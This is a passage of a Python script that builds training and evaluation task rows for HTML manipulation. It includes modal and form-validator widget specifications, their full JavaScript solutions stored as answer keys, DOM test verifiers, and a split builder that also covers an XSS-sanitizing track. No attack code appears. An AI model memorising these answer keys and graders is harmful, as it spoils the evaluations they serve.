            "Wire `#open-modal` to reveal `#modal-dialog` (`hidden = false`, `aria-hidden = 'false'`), "
            "and wire both `#close-modal` click and document `Escape` keydown to hide it (`hidden = true`, `aria-hidden = 'true'`)."
        )
        dom_test_js = """
const openBtn = document.getElementById('open-modal');
const closeBtn = document.getElementById('close-modal');
const dlg = document.getElementById('modal-dialog');
const initHidden = dlg.hidden && dlg.getAttribute('aria-hidden') === 'true';
openBtn.click();
const opened = !dlg.hidden && dlg.getAttribute('aria-hidden') === 'false';
closeBtn.click();
const closedBtn = dlg.hidden && dlg.getAttribute('aria-hidden') === 'true';
openBtn.click();
document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
const closedEsc = dlg.hidden && dlg.getAttribute('aria-hidden') === 'true';
return { checks: { initHidden, opened, closedBtn, closedEsc } };
"""
    else:  # form_validator
        shell_body = (
            '<section class="w23-widget" data-widget="form-validator">\n'
            '  <form id="contact-form" novalidate>\n'
            f'    <p>{snippets[0]}</p>\n'
            '    <div><label for="f-name">Name</label><input id="f-name" name="name" type="text" required></div>\n'
            '    <div><label for="f-email">Email</label><input id="f-email" name="email" type="email" required></div>\n'
            '    <button id="f-submit" class="button is-primary" type="submit">Send</button>\n'
            '    <p id="form-status" role="status" aria-live="polite"></p>\n'
            '  </form>\n'
            '</section>'
        )
        script = (
            "<script>\n"
            "(function() {\n"
            "  const form = document.getElementById('contact-form');\n"
            "  const nameEl = document.getElementById('f-name');\n"
            "  const emailEl = document.getElementById('f-email');\n"
            "  const statusEl = document.getElementById('form-status');\n"
            "  form.addEventListener('submit', (e) => {\n"
            "    e.preventDefault();\n"
            "    const nameOk = nameEl.value.trim().length >= 2;\n"
            "    const emailOk = /^[^\\s@]+@[^\\s@]+\\.[^\\s@]+$/.test(emailEl.value.trim());\n"
            "    nameEl.setAttribute('aria-invalid', String(!nameOk));\n"
            "    emailEl.setAttribute('aria-invalid', String(!emailOk));\n"
            "    if (!nameOk || !emailOk) {\n"
            "      statusEl.dataset.state = 'error';\n"
            "      statusEl.textContent = 'Please enter a valid name and email address.';\n"
            "    } else {\n"
            "      statusEl.dataset.state = 'success';\n"
            "      statusEl.textContent = 'Submitted for ' + nameEl.value.trim();\n"
            "    }\n"
            "  });\n"
            "})();\n"
            "</script>"
        )
        spec = (
            "Intercept `#contact-form` `submit` (`e.preventDefault()`). Validate `#f-name` (trimmed length >= 2) "
            "and `#f-email` (valid email format). Set `aria-invalid` to `'true'`/`'false'` on each input. "
            "If invalid, set `#form-status` `data-state='error'` and error text; if valid, set `data-state='success'` "
            "and text `'Submitted for <name>'`."
        )
        dom_test_js = """
const form = document.getElementById('contact-form');
const nameEl = document.getElementById('f-name');
const emailEl = document.getElementById('f-email');
const statusEl = document.getElementById('form-status');
form.dispatchEvent(new Event('submit', { bubbles: true, cancelable: true }));
const badEmpty = statusEl.dataset.state === 'error' && nameEl.getAttribute('aria-invalid') === 'true' && emailEl.getAttribute('aria-invalid') === 'true';
nameEl.value = 'Ada Lovelace';
emailEl.value = 'not-an-email';
form.dispatchEvent(new Event('submit', { bubbles: true, cancelable: true }));
const badEmail = statusEl.dataset.state === 'error' && nameEl.getAttribute('aria-invalid') === 'false' && emailEl.getAttribute('aria-invalid') === 'true';
emailEl.value = 'ada@analytical.org';
form.dispatchEvent(new Event('submit', { bubbles: true, cancelable: true }));
const okSubmit = statusEl.dataset.state === 'success' && emailEl.getAttribute('aria-invalid') === 'false' && statusEl.textContent.includes('Ada Lovelace');
return { checks: { badEmpty, badEmail, okSubmit } };
"""

    shell_html = h2i.build_self_contained_html(shell_body, oss_css, title=f"Interactive {pattern}")
    complete_html = h2i.build_self_contained_html(shell_body + "\n" + script, oss_css, title=f"Interactive {pattern}")
    split = comp["split"]
    shot_png = lib.assets_dir_for(split, "widgets") / f"{comp['comp_id']}_{pattern}.png"
    try:
        lib.render_html_to_png(complete_html, shot_png, width=512, height=384)
    except Exception:
        return None
    rel_png = lib.repo_rel(shot_png)
    user_text = (
        f"Implement the interactive JavaScript behavior for this `{pattern}` widget using the styled OSS HTML shell below.\n\n"
        f"Behavior specification:\n{spec}\n\n"
        f"```html\n{shell_html}\n```"
    )
    verifier = {
        "kind": "html_interactive_dom",
        "widget_pattern": pattern,
        "dom_test_js": dom_test_js.strip(),
    }
    return lib.make_multimodal_row(
        row_id=f"w23_widget_{split}_{comp['comp_id']}_{pattern}",
        split=split,
        family="html-manipulation",
        track="html-interactive-widget",
        task_type=f"interactive_{pattern}",
        oss_repo=comp["repo"],
        oss_license=comp["license"],
        oss_file=comp["oss_file"],
        oss_commit=comp["commit"],
        image_paths=[rel_png],
        system_prompt=SYSTEM_WIDGET,
        user_text=user_text,
        assistant_output=complete_html,
        verifier=verifier,
        extra_meta={"widget_pattern": pattern, "css_file": comp["css_file"]},
    )


# ---------------------------------------------------------------------------
# Unified builder for Part 2B (tracks 2b - 2f)
# ---------------------------------------------------------------------------

def build_html_manipulation(max_workers: int = 8) -> tuple[list[dict[str, Any]], list[dict[str, Any]]]:
    train_comps, eval_comps = h2i.harvest_oss_html_components()
    all_train: list[dict[str, Any]] = []
    all_eval: list[dict[str, Any]] = []

    def _run_split(comps: list[dict[str, Any]], targets: dict[str, int]) -> list[dict[str, Any]]:
        rows: list[dict[str, Any]] = []
        # 2b: visual bugfix
        bug_jobs = [(c, i) for i, c in enumerate(comps)]
        bug_rows = h2i._balanced_take(lib.run_parallel(_build_one_bugfix, bug_jobs, max_workers=max_workers), targets["bugfix"])
        rows.extend(bug_rows)
        # 2c: a11y semantic refactor
        a11y_rows = h2i._balanced_take(lib.run_parallel(_build_one_a11y, comps, max_workers=max_workers), targets["a11y"])
        rows.extend(a11y_rows)
        # 2d: xss sanitize
        xss_jobs = [(c, i) for i, c in enumerate(comps)]
        xss_rows = h2i._balanced_take([_build_one_xss(j) for j in xss_jobs], targets["xss"])
        rows.extend(xss_rows)
        # 2e: html to json extract
        json_rows = h2i._balanced_take(lib.run_parallel(_build_one_html2json, comps, max_workers=max_workers), targets["html2json"])
        rows.extend(json_rows)
        # 2f: interactive widget
        w_jobs = [(c, i) for i, c in enumerate(comps)]
        w_rows = h2i._balanced_take(
            lib.run_parallel(lambda j: _make_interactive_widget(j[0], j[1]), w_jobs, max_workers=max_workers),
            targets["widget"],
        )
        rows.extend(w_rows)
        return rows

    train_targets = {"bugfix": 32, "a11y": 28, "xss": 28, "html2json": 28, "widget": 24}
    eval_targets = {"bugfix": 10, "a11y": 10, "xss": 10, "html2json": 10, "widget": 8}

    all_train = lib.self_verify_rows(_run_split(train_comps, train_targets), max_workers=max_workers)
    all_eval = lib.self_verify_rows(_run_split(eval_comps, eval_targets), max_workers=max_workers)
    return all_train, all_eval


def main() -> None:
    parser = argparse.ArgumentParser(description="Build Wave 23 Part 2B: HTML manipulation tracks (2b-2f).")
    parser.add_argument("--workers", type=int, default=8)
    args = parser.parse_args()
    train_rows, eval_rows = build_html_manipulation(max_workers=args.workers)
    lib.save_jsonl(lib.TRAIN_OUT_DIR / "part2b_html_manipulation.jsonl", train_rows)
    lib.save_jsonl(lib.EVAL_OUT_DIR / "part2b_html_manipulation.jsonl", eval_rows)
    from collections import Counter
    tc = Counter(r["track"] for r in train_rows)
    ec = Counter(r["track"] for r in eval_rows)
    tp = sum(1 for r in train_rows if r["verifier"]["self_check_passed"])
    ep = sum(1 for r in eval_rows if r["verifier"]["self_check_passed"])
    print(f"[part2b html-manip] train={len(train_rows)} (pass={tp}/{len(train_rows)}) {dict(tc)}")
    print(f"[part2b html-manip] eval={len(eval_rows)} (pass={ep}/{len(eval_rows)}) {dict(ec)}")


if __name__ == "__main__":
    main()
